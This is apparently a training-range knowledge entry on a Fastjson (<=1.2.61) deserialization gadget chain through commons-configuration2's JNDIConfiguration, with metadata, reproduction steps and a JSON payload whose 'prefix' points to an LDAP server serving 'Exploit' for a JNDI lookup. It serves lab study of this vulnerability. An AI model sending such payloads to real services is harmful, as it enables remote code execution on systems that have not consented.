---
id: v161-commons-config2-jndi
title: Commons-Configuration2 JNDIConfiguration (<=1.2.61)
category: FastJSON 1.2.60~1.2.67 Specific Chains
navLabel: 1.2.61 JNDIConfiguration2
navOrder: 13
learnOrder: 21
difficulty: Beginner
affected: Original scenario
scenario: v161-commons-config2-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: "Corresponds to Fastjson <=1.2.61 in the documentation. Requires commons-configuration2 2.8.0 with AutoType enabled."
source: 1.0.0
versions: 1.2.61~1.2.62
---

# Commons-Configuration2 JNDIConfiguration (<=1.2.61)

## Overview
Corresponds to Fastjson <=1.2.61 in the documentation. Requires commons-configuration2 2.8.0 with AutoType enabled.

## Scenario information
- Version: <=1.2.61
- Dependency: commons-configuration2:2.8.0
- Method: JNDI

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type": "org.apache.commons.configuration2.JNDIConfiguration",
  "prefix": "ldap://127.0.0.1:1389/Exploit"
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Commons-Configuration2 JNDIConfiguration (<=1.2.61)" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `v161-commons-config2-jndi`
- Default endpoint: `/api/parse`
